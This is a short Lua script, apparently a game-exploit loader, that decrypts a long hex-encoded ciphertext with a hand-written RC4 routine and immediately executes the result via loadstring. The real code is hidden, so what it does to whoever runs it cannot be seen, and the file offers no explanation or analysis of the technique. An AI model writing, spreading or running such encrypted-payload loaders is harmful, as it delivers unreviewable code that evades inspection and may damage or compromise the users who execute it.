--[[ ⚓ El Capitan on top ]]
local k="3d0379c818214a3b9656fc9b1036515ebb820467750556c5680797ca90d93e21"
local d="ffb2ea3a29e14dd50fc020fb2c82b6043d854ff9f721a1fd12763b0def232e02705755e91e4dfd03c54372bf8d9db0782be07b37e8c0703a14a98bbfd7b1997074c3f78a9dd801f4a8a94569a375f5b86b0640fd9fd2c3ba90349e087cabda3f04d7c19c876cd431635f84253b0119c42dbefd3ad1dba64ab1e47fdefcc3b44d4e29623458f79eff81c2aa7d4f0ea6783a9baaf0f81e1fcbde41722dfe5aacbf49a83013fe64082bee57974a6b1b6fa0b409923f5bfa8ce8ef99fefedd10a19f93bbd0f32cf0528a6ca020489c4c72910522f8f528ee570ff1bbe5eb79187f07085c01e7014415227bec574359062d8091793c92187a597eeaab68cca7ac41221d5835fce3519aafb2b336d15507c3d19e9e0a801ab4807b84205c75ffedc43828fab754dad94ac30af9af806046c946d6ed713cfd4f14731f864ec4677fff2c76595bf05f9ebadf699ee23394ab9899beb87367c811b75aeb241e9b896c1977ab456d6c6a250c38695dce8e24d38d311eeb4a90088cb1f9cabd35407263b8c747f6280f5202d228d63484430be405c2e61c45533c55b8ed553f6e1b4fe4901bfbe1d5c50d3d1526335cae5d8721fb22a4405a7223a4829a86f527f7f584444dbfc2ca195741f31b37be6b2e21597094a951507b4ccd855c8c5b0a9e753f5a71"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
